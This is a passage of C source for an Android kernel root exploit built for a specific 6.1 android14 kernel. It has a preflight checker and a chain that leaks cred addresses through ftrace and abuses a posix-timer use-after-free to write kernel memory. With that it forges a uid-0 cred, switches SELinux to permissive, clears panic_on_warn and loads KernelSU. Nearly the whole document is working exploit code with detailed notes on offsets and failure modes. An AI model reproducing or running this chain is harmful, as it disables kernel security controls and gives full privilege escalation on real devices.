 * It answers the three questions that decide whether the exploit will work:
 *   1. is the static address table right?       -> kallsyms slide consensus
 *   2. is the hardcoded alloc call site right?  -> observed site == static+slide
 *   3. can this uid drive ftrace at all?        -> tracefs access matrix
 */

#define PF_MAXSITE 64
#define PF_MAXSYM 16

struct pf_sym
{
    const char *name;
    unsigned long long st;
};

/* Every link-time symbol this build hardcodes.  If they all agree on one
 * KASLR slide, the whole table is confirmed against the running kernel. */
static const struct pf_sym g_pf_syms[] = {
    { "root_user", ROOT_USER_STATIC },
    { "init_user_ns", INIT_USER_NS_STATIC },
    { "init_ucounts", INIT_UCOUNTS_STATIC },
    { "init_groups", INIT_GROUPS_STATIC },
    { "selinux_state", SELINUX_STATE_STATIC },
    { "panic_on_warn", PANIC_ON_WARN_STATIC },
    { "__tracepoint_sys_exit", TP_STATIC },
};
#define PF_NSYM ((int)(sizeof(g_pf_syms) / sizeof(g_pf_syms[0])))

static int g_pf_fail;

static void pf_check(const char *what, int ok, const char *detail)
{
    logf("  [%s] %-34s %s\n", ok ? "PASS" : "FAIL", what, detail ? detail : "");
    if (!ok)
        g_pf_fail++;
}

static void pf_info(const char *what, const char *detail)
{
    logf("  [ .. ] %-34s %s\n", what, detail ? detail : "");
}

/* Runtime address of a symbol, 0 when the kernel hides it. */
static unsigned long long kallsyms_lookup(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    char ln[512];
    unsigned long long a = 0;

    if (!f)
        return 0;
    while (fgets(ln, sizeof(ln), f))
    {
        unsigned long long v;
        char type[16], nm[256];

        if (sscanf(ln, "%llx %15s %255s", &v, type, nm) != 3)
            continue;
        if (!strcmp(nm, name))
        {
            a = v;
            break;
        }
    }
    fclose(f);
    return a;
}

static int pf_access(const char *rel, int mode, const char *label)
{
    int fd = open(trf(rel), mode);
    int ok = fd >= 0;
    int e = errno;
    char d[200];

    if (ok)
        close(fd);
    snprintf(d, sizeof(d), "%s -> %s", rel, ok ? "ok" : strerror(e));
    pf_check(label, ok, d);
    return ok;
}

struct pf_site
{
    unsigned long long site;
    unsigned long long ptr;
};

/*
 * Observe the real kmem_cache_alloc call site of the posix timer cache.
 * This is the one value in the whole profile that cannot be derived at
 * run time, so it is read straight out of the trace instead of trusted.
 */
static int pf_probe_sites(struct pf_site *out, int max)
{
    unsigned char *raw = malloc(8u << 20);
    pid_t p;
    long n;
    int cnt = 0;

    if (!raw)
        return -1;
    enable_events();
    prefill_timers(64);
    trace_start();
    p = fork();
    if (p == 0)
    {
        for (int i = 0; i < 64; i++)
        {
            timer_t t;
            timer_create(CLOCK_PROCESS_CPUTIME_ID, NULL, &t);
        }
        _exit(0);
    }
    waitpid(p, NULL, 0);
    trace_stop();
    n = read_cpu(g_cpu, raw, 8u << 20);
    for (size_t i = 8; i + 32 <= (size_t)n && cnt < max; i += 4)
    {
        unsigned long long site = u64(raw, i);
        unsigned long long ptr = u64(raw, i + 8);
        unsigned long long req = u64(raw, i + 16);
        unsigned long long alc = u64(raw, i + 24);

        if (u32(raw, i - 4) != (unsigned)p)
            continue;
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        if (req != TIMER_ALLOC || alc != TIMER_ALLOC)
            continue;
        out[cnt].site = site;
        out[cnt].ptr = ptr;
        cnt++;
    }
    free(raw);
    return cnt;
}

static int preflight_main(void)
{
    struct utsname un;
    unsigned long long slides[PF_MAXSYM];
    int nslide = 0, i, nsite;
    unsigned long long slide = 0;
    char d[320];
    struct pf_site sites[PF_MAXSITE];

    setvbuf(stdout, NULL, _IONBF, 0);
    memset(&un, 0, sizeof(un));
    logf("==== iPA2453 preflight (read only) ====\n");

    /* ---- 1. identity ------------------------------------------------- */
    if (!uname(&un))
        logf("[pf] uname -r = %s\n", un.release);
    {
        FILE *f = fopen("/proc/version", "r");

        if (f)
        {
            char ln[256];

            if (fgets(ln, sizeof(ln), f))
            {
                ln[strcspn(ln, "\n")] = 0;
                logf("[pf] version = %s\n", ln);
            }
            fclose(f);
        }
    }
    snprintf(d, sizeof(d), "%s", un.release);
    pf_check("kernel release", !strncmp(un.release, "6.1.172-android14-11", 19), d);
    {
        FILE *f = fopen("/proc/cmdline", "r");

        if (f)
        {
            char ln[256];

            if (fgets(ln, sizeof(ln), f))
            {
                ln[strcspn(ln, "\n")] = 0;
                logf("[pf] cmdline = %s\n", ln);
            }
            fclose(f);
        }
    }

    /* ---- 2. tracefs root and access matrix --------------------------- */
    {
        static const char *cands[2];
        struct stat st;

        cands[0] = "/sys/kernel/tracing";
        cands[1] = "/sys/kernel/debug/tracing";
        for (i = 0; i < 2; i++)
        {
            snprintf(d, sizeof(d), "%s/per_cpu", cands[i]);
            if (!stat(cands[i], &st) && S_ISDIR(st.st_mode) &&
                !stat(d, &st) && S_ISDIR(st.st_mode))
            {
                snprintf(g_trbuf, sizeof(g_trbuf), "%s", cands[i]);
                break;
            }
        }
    }
    logf("[pf] tracefs root = %s\n", g_trbuf);
    pf_access("per_cpu/cpu0/trace_pipe_raw", O_RDONLY, "read trace_pipe_raw");
    pf_access("tracing_on", O_WRONLY, "write tracing_on");
    pf_access("events/kmem/rss_stat/trigger", O_WRONLY, "enable kmem events");
    pf_access("buffer_size_kb", O_WRONLY, "enlarge ring buffer");
    pf_access("trace", O_WRONLY, "clear trace buffer");

    /* ---- 3. kallsyms slide consensus --------------------------------- */
    logf("[pf] --- kallsyms slide consensus ---\n");
    for (i = 0; i < PF_NSYM; i++)
    {
        unsigned long long v = kallsyms_lookup(g_pf_syms[i].name);
        unsigned long long s;

        if (!v)
        {
            pf_info(g_pf_syms[i].name, "not visible (kptr_restrict?)");
            continue;
        }
        s = v - g_pf_syms[i].st;
        if (s & 0xffffff0000000000ULL)
        {
            snprintf(d, sizeof(d), "runtime=%#llx static=%#llx -> nonsense", v, g_pf_syms[i].st);
            pf_check(g_pf_syms[i].name, 0, d);
            continue;
        }
        if (nslide < PF_MAXSYM)
            slides[nslide++] = s;
        snprintf(d, sizeof(d), "runtime=%#018llx slide=%#llx", v, s);
        pf_info(g_pf_syms[i].name, d);
    }
    if (!nslide)
    {
        pf_check("kallsyms slide consensus", 0, "no symbol visible - kptr_restrict=1?");
    }
    else
    {
        int ok = 1;

        for (i = 1; i < nslide; i++)
            if (slides[i] != slides[0])
                ok = 0;
        slide = slides[0];
        snprintf(d, sizeof(d), "%d/%d symbols agree, slide=%#llx%s", nslide, PF_NSYM, slide,
                 (slide & 0xfff) ? " (NOT page aligned!)" : "");
        pf_check("kallsyms slide consensus", ok && !(slide & 0xfff), d);
    }

    /* ---- 4. the hardcoded allocation call site ----------------------- */
    logf("[pf] --- timer allocation call site ---\n");
    pin(g_cpu);
    nsite = pf_probe_sites(sites, PF_MAXSITE);
    logf("[pf] timer alloc sites observed = %d\n", nsite);
    if (nsite <= 0)
    {
        pf_check("timer alloc call site", 0,
                 "no 0x108 allocation in the trace (tracefs permission or event ids?)");
    }
    else
    {
        int found = 0, distinct = 0;
        unsigned long long lows[PF_MAXSITE];

        for (i = 0; i < nsite; i++)
        {
            unsigned long long low = sites[i].site & 0x1fffffULL;
            int j, dup = 0;

            for (j = 0; j < distinct; j++)
                if (lows[j] == low)
                    dup = 1;
            if (!dup && distinct < PF_MAXSITE)
                lows[distinct++] = low;
            if (low == TIMER_SITE_LOW21)
                found++;
            if (i < 6)
            {
                snprintf(d, sizeof(d), "site=%#018llx low21=%#07llx", sites[i].site, low);
                pf_info("observed alloc site", d);
            }
        }
        snprintf(d, sizeof(d), "%d distinct low21, hardcoded %#llx seen %d time(s)",
                 distinct, TIMER_SITE_LOW21, found);
        pf_check("hardcoded low21 matches reality", found > 0, d);
        if (distinct > 1)
            snprintf(d, sizeof(d), "other low21: ");
        for (i = 0; i < distinct; i++)
        {
            snprintf(d + strlen(d), sizeof(d) - strlen(d), "%s%#llx", i ? "," : "",
                     lows[i]);
        }
        pf_info("distinct call sites", d);
        if (slide)
        {
            unsigned long long s = sites[0].site - STATIC_TIMER_SITE;

            snprintf(d, sizeof(d), "observed-static=%#llx slide=%#llx", s, slide);
            pf_check("observed site == static+slide", s == slide, d);
        }
        else
        {
            pf_info("slide cross check", "skipped (no kallsyms)");
        }
        {
            unsigned long long v = kallsyms_lookup("do_timer_create");

            if (v && slide)
            {
                unsigned long long lt = v - slide;
                unsigned long long site = lt + 0xa8ULL;

                snprintf(d, sizeof(d),
                         "do_timer_create link=%#018llx, +0xa8 -> %#018llx low21=%#llx",
                         lt, site, site & 0x1fffffULL);
                pf_check("do_timer_create+0xa8 == our site",
                         (site & 0x1fffffULL) == TIMER_SITE_LOW21, d);
            }
        }
    }

    /* ---- 5. slab geometry -------------------------------------------- */
    {
        unsigned long long cs = slab_object_size("cred_jar");
        unsigned long long ts = slab_object_size("posix_timers_cache");

        snprintf(d, sizeof(d), "cred_jar obj=%#llx (profile %#llx)", cs, CRED_ALLOC);
        pf_check("cred_jar object size", !cs || cs == CRED_ALLOC, d);
        snprintf(d, sizeof(d), "posix_timers_cache obj=%#llx (profile %#llx)", ts, TIMER_ALLOC);
        pf_check("posix_timers_cache object size", !ts || ts == TIMER_ALLOC, d);
        snprintf(d, sizeof(d), "cred request %s", (CRED_REQ_A == CRED_REQ_B) ? "single" : "0xb0 or 0xb8, both accepted");
        pf_info("cred request size", d);
    }

    /* ---- 6. environment hints ---------------------------------------- */
    /* The layout the fake cred depends on, read from the kernel itself. */
    {
        struct cred_layout L = g_lay;

        if (btf_fill_layout(&L))
        {
            pf_info("BTF layout", "/sys/kernel/btf/vmlinux unreadable - the compiled profile is used");
        }
        else
        {
            int diff = (L.uid_off != g_lay.uid_off) ||
                       (L.euid_off != g_lay.euid_off) ||
                       (L.cap_inh != g_lay.cap_inh) ||
                       (L.cap_eff != g_lay.cap_eff) ||
                       (L.securebits_off != g_lay.securebits_off) ||
                       (L.user_off != g_lay.user_off) ||
                       (L.task_cred_off != g_lay.task_cred_off) ||
                       (L.cred_size != g_lay.cred_size);

            snprintf(d, sizeof(d),
                     "uid %#x->%#x cap %#x->%#x user %#x->%#x task_cred %#x->%#x sizeof(cred) %#x->%#x",
                     g_lay.uid_off, L.uid_off, g_lay.cap_inh, L.cap_inh,
                     g_lay.user_off, L.user_off, g_lay.task_cred_off,
                     L.task_cred_off, g_lay.cred_size, L.cred_size);
            pf_info("BTF layout", d);
            pf_check("cred layout shape", layout_sane(&L),
                     "uid < euid < securebits < cap_inheritable");
            if (diff)
                logf("  [PASS] the compiled profile differs from BTF - the binary uses the BTF values\n");
            else
                logf("  [PASS] the compiled profile matches BTF\n");
            btf_dump_layout(&L, "btf");
        }
    }

    {
        struct stat st;
        int adb = !stat("/data/adb", &st);
        int su = !stat("/system/bin/su", &st);

        snprintf(d, sizeof(d), "/data/adb=%s /system/bin/su=%s", adb ? "yes" : "no",
                 su ? "yes" : "no");
        pf_info("root environment", d);
    }

    logf("==== preflight %s: %d failing check(s) ====\n", g_pf_fail ? "FAILED" : "PASSED",
         g_pf_fail);
    return g_pf_fail ? 2 : 0;
}

static int btf_mode_main(void)
{
    struct cred_layout L = g_lay;

    setvbuf(stdout, NULL, _IONBF, 0);
    logf("==== kernel layout ====\n");
    btf_dump_layout(&g_lay, "profile");
    if (btf_fill_layout(&L))
    {
        logf("[!] /sys/kernel/btf/vmlinux unreadable or incomplete\n");
        logf("[!] the compiled-in profile would be used as is\n");
        return 2;
    }
    btf_dump_layout(&L, "btf");
    logf("[btf] sizeof(struct cred) = %#x\n", L.cred_size);
    if (L.uid_off != g_lay.uid_off || L.cap_inh != g_lay.cap_inh ||
        L.task_cred_off != g_lay.task_cred_off)
        logf("[btf] THE PROFILE DIFFERS FROM THIS KERNEL - the binary uses the BTF values\n");
    else
        logf("[btf] the compiled profile matches this kernel\n");
    return 0;
}
int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    /*
     * The community app drives the binary as "timer --conf <path> <mode>".
     * This build has the profile compiled in, so the conf path is dropped
     * and the mode is taken from the next argument.  Accepting that call
     * shape means this binary can be dropped in as /data/local/tmp/timer
     * in front of that app.
     */
    if (argc > 3 && !strcmp(argv[1], "--conf"))
    {
        argv[1] = argv[3];
        argv[2] = NULL;
        argc = 2;
        logf("[+] conf argument ignored, using built-in profile\n");
    }
    if (argc > 1 && !strcmp(argv[1], "btf"))
        return btf_mode_main();
    if (argc > 1 && (!strcmp(argv[1], "preflight") || !strcmp(argv[1], "pf")))
        return preflight_main();

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
    {
        shell_mode = 1;
        g_full_shell = 1;
        g_fake_stage = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "sites")) {
        setvbuf(stdout, NULL, _IONBF, 0);
        pin(g_cpu);
        logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
        dump_sites();
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    /* alias used by the community app: the real-cred zero-write chain */
    if (argc > 1 && !strcmp(argv[1], "verify"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "diag"))
    {
        g_fake_stage = 1;
        g_diag = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    {
        unsigned long long cs = slab_object_size("cred_jar");
        unsigned long long ts = slab_object_size("posix_timers_cache");
        struct utsname un;

        if (cs)
        {
            if (cs != CRED_ALLOC)
                logf("[!] cred_jar object size is %#llx, profile says %#llx\n",
                     cs, CRED_ALLOC);
            g_cred_alloc = cs;
        }
        logf("[+] cred_jar obj=%#llx (profile %#llx) posix_timers obj=%#llx\n",
             g_cred_alloc, CRED_ALLOC, ts);
        if (ts && ts != TIMER_ALLOC)
            logf("[!] posix_timers_cache object size %#llx, profile %#llx\n",
                 ts, TIMER_ALLOC);
        if (!uname(&un))
        {
            logf("[+] uname -r = %s\n", un.release);
            if (strncmp(un.release, "6.1.172-android14-11", 19))
                logf("[!] kernel release does not match this profile\n");
        }
    }
    enable_events();
    kick_rss();
    usleep(50000);

        {
            /* The profile is only a guess about the layout; the kernel
             * itself knows better.  When BTF is readable every offset the
             * fake cred depends on comes from it. */
            struct cred_layout L = g_lay;

            if (!btf_fill_layout(&L))
            {
                if (!layout_sane(&L))
                {
                    logf("[!] the BTF layout is not usable; refusing to write a cred\n");
                    btf_dump_layout(&L, "btf");
                    return 1;
                }
                g_lay = L;
                logf("[+] kernel layout taken from BTF\n");
                btf_dump_layout(&g_lay, "btf");
            }
            else
                logf("[!] BTF layout unavailable - using the compiled profile\n");
        }
    {
        int discovered = 0;

        for (int attempt = 1; attempt <= 3; attempt++)
        {
            logf("[+] page event discovery attempt=%d/3\n", attempt);
            if (discover_page_types(raw) == 0)
            {
                discovered = 1;
                break;
            }
            usleep(500000);
        }
        if (!discovered)
        {
            logf("[-] page event discovery failed; no UAF was triggered\n");
            return 1;
        }
    }
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
        {
            /* No BTF: the size the kernel asked for in the kmem trace
             * identifies the struct cred family. */
            const struct layout_set *s = layout_for_size(g_cred_req_seen);

            if (!g_lay.from_btf && s)
            {
                layout_apply(s);
                logf("[+] layout selected from the measured sizeof(cred)=%#llx\n",
                     g_cred_req_seen);
                btf_dump_layout(&g_lay, "sel");
            }
            else if (!g_lay.from_btf)
                logf("[!] unknown sizeof(cred)=%#llx - keeping the profile\n",
                     g_cred_req_seen);
        }
        if (!layout_sane(&g_lay))
        {
            logf("[-] the struct cred layout is not sane; refusing to continue\n");
            btf_dump_layout(&g_lay, "bad");
            return 1;
        }

    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage && !g_full_shell && write_ksu_script() != 0)
    {
        /* No usable stage script means no handoff.  Stop before the plants
         * touch anything, and release the blocked child the same way the
         * leak-only path does. */
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[-] stage script not usable; aborting before any plant\n");
        return 1;
    }
    ensure_pool();
    ensure_raw();

    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + g_lay.uid_off, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
        if (g_child_task)
        {
            if (defeat_vr(g_child_task, raw))
                park_forever("shell vr de-tag failed");
        }
        else
            logf("[-] shell vr de-tag skipped: child task not leaked\n");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");

        /* SELinux must be Permissive before the child runs anything, and this
         * write is load-bearing -- skipping it was tried and does not work.
         *
         * The child carries the fabricated cred: uid 0, CAP_FULL_SET, and a
         * blob page we filled ourselves.  With SELinux Enforcing it still gets
         * EACCES on /sys/fs/selinux/enforce and its report never reaches the
         * parent (`child report missing (n=0)`), because the forged blob does
         * not land in selinux's slot of the stacked LSM blob.  Permissive is
         * what makes the child able to act at all.
         *
         * The plant also has to come first for a second reason: `g_slide` is
         * derived from the timer allocation site captured during a plant, and
         * defeat_vr() cannot compute the absolute address of
         * __tracepoint_sys_exit without it.
         *
         * THE OFFSET IS state-7, NOT state.  This is measured, not inherited
         * on faith.  rb_erase stores a pointer, so the primitive is an 8-byte
         * zero.  BTF gives the struct head as
         *
         *   +0x0 enforcing(_Bool)  +0x1 initialized(_Bool)  +0x2 policycap[8]
         *
         * Writing at +0 clears `enforcing` AND `initialized`, and
         * selinux_initialized() == false poisons everything: every
         * security_sid_to_context_core() fails ("called before initial
         * load_policy on unknown SID"), zygote aborts each app it forks with
         *
         *   JNI FatalError: selinux_android_setcontext(...) failed
         *
         * and system_server ends up with an empty registry -- `service list`
         * returns "Found 0 services", which from the outside reads as "the
         * KernelSU manager opens and closes itself".
         *
         * state-7 makes the same 8-byte window end exactly at `enforcing`, so
         * `initialized` and `policycap` survive.  The seven bytes at
         * [state-7, state) belong to whatever precedes the struct in .bss;
         * they are clobbered, and the measured cost is nothing observable --
         * the framework came up normally with zero aborts. */
        logf("[+] fake: set SELinux permissive before vr\n");
        g_rel_mode = 1;
        g_rel_static = SELINUX_STATE_STATIC - 7;
        g_rel_off = 0;
        /* This plant is a pure race and misses often -- several consecutive
         * cold-boot attempts have been seen to miss it outright.  Every miss is
         * retryable (the target just exec'd before the stale node was
         * reclaimed), so a few more attempts are free.  If even those miss,
         * exit instead of parking: the caller starts a fresh process, which is
         * much faster than a human having to kill a stuck attempt. */
        if (stage_write_retry(0, 0, "selinux", raw, 8, NULL))
        {
            logf("[!] selinux write missed 8 times; exiting for a fresh attempt\n");
            return 1;
        }
        g_rel_mode = 0;
        logf("[+] SELinux permissive set; getenforce=%s\n", getenforce_now());
        /*
         * The fake chain writes a non-zero parent pointer, so rb_erase takes
         * the parent fix-up path and hits the RB_EMPTY_NODE WARN in
         * timerqueue_del().  With panic_on_warn=1 that is a panic, so the
         * sysctl is cleared before the first fake plant.  It is readable
         * only now that SELinux is permissive.
         */
        {
            int pw = read_panic_on_warn();

            if (pw > 0)
            {
                logf("[+] clearing panic_on_warn before the fake plant\n");
                if (stage_write_retry(PANIC_ON_WARN_STATIC + g_slide, 0,
                                     "panic_on_warn", raw, 3, NULL))
                    park_forever("panic_on_warn write failed");
            }
            else if (pw < 0)
                logf("[!] panic_on_warn not readable; assuming 0\n");
        }

        logf("[+] waiting 10s before vr de-tag\n");
        sleep(10);

        if (defeat_vr(g_child_task, raw))
            park_forever("vr de-tag failed");
        memset(&fc, 0, sizeof(fc));
/*
 * The self-parent erase takes the RB_EMPTY_NODE WARN; this profile's
 * panic_on_warn is 0.  The sysctl is only readable after SELinux is
 * off, so the WARN cannot be gated before this plant.
 *
 * Point task->cred at the reclaimed page.  The fake cred starts at
 * the stale node address; rb_erase dirties uid/gid with the target,
 * so one zero write repairs them.
 */
{
    int plant_rc = stage_write_retry(g_child_task + g_lay.task_cred_off, 2,
                                     "fake_cred", raw, 3, &fc);

    if (plant_rc < 0)
        park_forever("fake cred write failed");
    if (plant_rc > 0)
    {
        // Every miss took the exec-success path: no stale timer node
        // is held, so the blocked cred child can be cleaned up.
        logf("[!] fake cred retry exhausted without a plant; cleaning up\n");
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        for (int i = 0; i < g_pool_n; i++)
        {
            close(g_pool[i][0]);
            close(g_pool[i][1]);
        }
        return 1;
    }
}
        if (!g_slide)
            park_forever("no KASLR slide");
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        if (stage_write_retry(fc.A + (g_lay.uid_off & ~7ULL), 0, "fake_uid", raw, 3, NULL))
            park_forever("fake uid fix failed");
        /* euid shares the word with the rb_left target on this layout, so it
         * needs its own zero plant (see the cred word grid in run_plant). */
        if (stage_write_retry(fc.A + (g_lay.euid_off & ~7ULL), 0, "fake_euid", raw, 3, NULL))
            park_forever("fake euid fix failed");

    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.uid == 0 && rep.euid == 0 && rep.setuid_ret == 0 &&
                rep.reuid == 0)
                g_root_ok = 1;
            else
                logf("[!] child did not reach root "
                     "(uid=%d euid=%d setuid=%d resuid=%d/%d/%d)\n",
                     rep.uid, rep.euid, rep.setuid_ret,
                     rep.ruid, rep.reuid, rep.rsuid);
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
            {
                int rf = open("/data/local/tmp/child_report.bin", O_RDONLY);

                if (rf >= 0)
                {
                    struct child_report r2;
                    ssize_t rr = read(rf, &r2, sizeof(r2));

                    close(rf);
                    if (rr == (ssize_t)sizeof(r2))
                        logf("[!] child report from file: uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                             r2.uid, r2.euid, r2.setuid_ret, r2.setuid_errno,
                             r2.ruid, r2.reuid, r2.rsuid);
                    else
                        logf("[!] child report file holds %zd bytes\n", rr);
                }
            }
            {
                int rf = open("/data/local/tmp/child_status.txt", O_RDONLY);

                if (rf >= 0)
                {
                    char b[1024];
                    ssize_t rr = read(rf, b, sizeof(b) - 1);

                    close(rf);
                    if (rr > 0)
                    {
                        b[rr] = 0;
                        logf("[!] child status file:\n%s", b);
                    }
                }
            }
        }

    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
        {
            if (WIFEXITED(st))
                logf("[+] child exited with code %d\n", WEXITSTATUS(st));
            else if (WIFSIGNALED(st))
                logf("[+] child was killed by signal %d\n", WTERMSIG(st));
        }
    }

    if (g_held == 0)
        logf("[+] success condition met: all exploit plants were reclaimed\n");
    else
        logf("[!] failure condition: %d exploit plant(s) were not reclaimed; reboot required\n",
             g_held);
    /* diag shares the fake chain but its stage script only prints
     * diagnostics -- it loads no module.  Letting it fall into the handoff
     * would have the parent wait for a `kernelsu` this run never asked for.
     * It still falls through to the g_held check below. */
    if (g_fake_stage && !g_full_shell && !g_diag)
    {
        /* Hard gate: never touch the KernelSU manager unless the credential
         * switch actually landed.
         *
         * Observed failure mode: the child's first report read
         * `uid=2000 euid=2000 resuid=0/0/0` -- the cred pointers had been
         * rewritten but the uid field repair had not taken, so it was not
         * root.  The old code logged a warning and carried on: it ran the
         * stage script (which reported `ksu missing` and did nothing) and then
         * restarted the manager against a driver that was never loaded, which
         * from the outside reads as "KSU opens, says not installed, and closes
         * by itself".
         *
         * Nothing below is safe on a half-successful run: the stage script is
         * only meaningful after a real root child.  Bail out and let the caller
         * start a fresh attempt. */
        if (!g_root_ok)
        {
            logf("[!] root child did not reach uid 0; skipping KernelSU "
                 "handoff and manager patching entirely\n");
            return 1;
        }
        logf("[+] root confirmed (uid 0); starting KernelSU handoff\n");
        /* The stage script (driven by the root child) loads kernelsu.ko and
         * runs post-fs-data / services / boot-completed.  Wait for the module
         * to appear before touching the manager -- starting it against a
         * driver-less KSU is what produced "not installed". */
        {
            int mod_ok = 0;

            for (int i = 0; i < 120; i++)
            {
                FILE *f = fopen("/proc/modules", "r");
                char line[256];

                if (f)
                {
                    while (fgets(line, sizeof(line), f))
                        if (!strncmp(line, "kernelsu ", 9))
                        {
                            mod_ok = 1;
                            break;
                        }
                    fclose(f);
                }
                if (mod_ok)
                    break;
                usleep(500000);
            }
            if (!mod_ok)
            {
                logf("[!] kernelsu module never appeared; not starting the "
                     "manager\n");
                return 1;
            }
            logf("[+] kernelsu module resident; proceeding to manager\n");
        }

        /* The module being resident is not the same as the handoff being
         * complete: post-fs-data / services / boot-completed can still fail
         * (a mislabelled ksud, a permission problem under restored Enforcing)
         * and the manager would then start against an unconfigured driver.
         * The stage script publishes its own verdict on stdout; require it. */
        {
            int init_ok = 0;
            FILE *f = fopen("/data/local/tmp/ksud-init.log", "r");
            char line[512];

            if (f)
            {
                while (fgets(line, sizeof(line), f))
                    if (!strncmp(line, "__INIT_DONE__", 13))
                    {
                        init_ok = 1;
                        break;
                    }
                fclose(f);
            }
            if (!init_ok)
            {
                logf("[!] ksud init stages did not complete; not starting the "
                     "manager\n");
                return 1;
            }
            logf("[+] ksud init stages complete; starting manager\n");
        }

        /* No seccomp patching.  No manager patching of any kind.
         *
         * An earlier revision zeroed `thread_info.flags` and then
         * `seccomp.mode` on candidate tasks captured from zygote's forks, on
         * the theory that the manager needs TIF_SECCOMP clear before it can
         * talk to the driver.  That theory does not hold, and acting on it is
         * destructive:
         *
         *  - Unnecessary.  A manager process whose own /proc/<pid>/status
         *    still read `Seccomp: 2` connected fine (logcat showed
         *    `KsuService: getPackages: 674` and the UI rendered jailbreak
         *    mode).  The driver fd does not care.
         *  - Unprovable target.  ftrace kmem records carry the *parent* pid;
         *    there is no way to tell which fork is the manager, so the capture
         *    accepted several candidates and patched all of them.
         *  - Destructive.  Zeroing the whole flags word also clears TIF_32BIT
         *    and every other bit on a live task; that has been observed to
         *    panic the kernel during the capture itself.
         *
         * What the driver really needs is a manager started *after* the LKM is
         * live and configured: libksud opens the driver once and keeps the fd,
         * so an instance started earlier caches a dead handle and never
         * retries.  Everything the handoff needs is already done by this
         * point -- the root child drove ksud late-load, kernelsu.ko is
         * resident, the init stages ran -- so one clean start is all that is
         * left. */
        logf("[+] starting KSU manager after verified handoff\n");
        {
            int stop_rc = system("am force-stop " KSU_PKG " 2>/dev/null");

            usleep(500000);
            if (stop_rc != 0)
            {
                /* A manager that survived the stop keeps the dead driver fd
                 * it cached, so starting the activity again would just bring
                 * that instance forward and produce the "opens then closes"
                 * symptom. */
                logf("[!] am force-stop failed (rc=%d); not starting the "
                     "manager\n", stop_rc);
                return 1;
            }
            if (system("am start -n " KSU_PKG "/.ui.MainActivity "
                       ">/dev/null 2>&1") != 0)
            {
                /* Do not report completion for a launch that did not happen:
                 * the runner keys its success on this exit status. */
                logf("[!] am start failed; handoff incomplete\n");
                return 1;
            }
        }
        logf("[+] fake chain complete; exiting (reboot still recommended to "
             "clear the boot-scoped driver state)\n");
        return 0;
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    if (g_diag)
        logf("[+] diag run complete\n");
    logf("[+] done\n");
    return 0;
}
